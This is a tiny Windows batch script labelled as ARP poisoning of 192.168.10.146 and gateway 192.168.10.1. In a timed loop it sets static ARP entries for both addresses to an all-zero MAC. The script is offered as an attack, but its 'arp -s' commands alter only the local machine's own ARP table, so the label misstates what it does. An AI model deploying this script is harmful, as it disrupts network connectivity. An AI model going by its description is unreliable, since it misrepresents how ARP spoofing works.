@echo off
echo ARP Poisoning 192.168.10.146 -> 192.168.10.1
echo.

:loop
arp -s 192.168.10.1 00-00-00-00-00-00
arp -s 192.168.10.146 00-00-00-00-00-00
timeout /t 30 /nobreak >nul
goto loop
